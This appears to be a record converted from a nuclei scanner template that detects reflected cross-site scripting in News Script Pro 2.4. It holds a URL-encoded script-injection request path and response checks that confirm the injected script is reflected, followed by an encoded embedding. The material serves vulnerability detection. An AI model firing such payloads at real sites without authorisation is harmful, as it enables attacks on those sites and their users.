# Slot: 9e3cfe3cfc5bc1e2
## Domain
security/nuclei/medium

## Invariant
News Script Pro 2.4 - Cross-Site Scripting

## Context
tags: newsscript, xss, vuln
cwe: CWE-80
provenance: nuclei-templates/http/vulnerabilities/other/news-script-xss.yaml

## Actions
- mimic:http_request method=GET paths=['{{BaseURL}}/preview.php/mn71q%22%3E%3Cscript%3Ealert(document.domain)%3C/script%3Ep15vr?cat_id=&p=2']

## Gate
- dsl part=body values=['contains_all(body, "News Script PHP Pro", "<script>alert(document.domain)</script>")', 'contains(content_type, "text/html")', 'status_code == 200'] cond=and

## Embedding
6fj4ByUF9APjFAYKDRYKD/QN/vwXEgvb8hcK/vzM+Orw+AgL+vYOHQkD9P3+8f8KAAIdA/EJCfAWDvEH9BnKIfUL9PrwCQADBSIDFgToBPjzCej4AQoBGB4G9vghAOrvFgT4fvAPD/kV8efmAAME9xXoA9z5AQcABPMZCfkgBBr6CQf3CA36CAL0FvII9/Py+RTjFfsA/CPr8O4HCfX4/QT7/yIG1gERBvXv9v7l8fkGBhkXAOLkKv72+vkFDvf2/QgMDPsJB+slGfb42/8R8gj46vkR+ur5+ysRC+YC+oHw7Anw8Af5/hofEe7P/f8a3wQH++7y8gwGIRAQ7Qb1G98NBAQQ9hP29gHcCvr++xL1BREGGf8M7w38AxID7vkS8Qn4Fgf7LgAL+hH16PILFwMOBQQU7vgaAvTv6PQP/Y/zEwPv7Q7W8woMFfwH7R0JAAAFAf4/G/sH7RcHAvP5Bgb5BQD9AgjnB+7x/fAU/hDv+hHq/wYQE+8D9QD2BxLk

## Metadata
- source: marked
- severity: medium
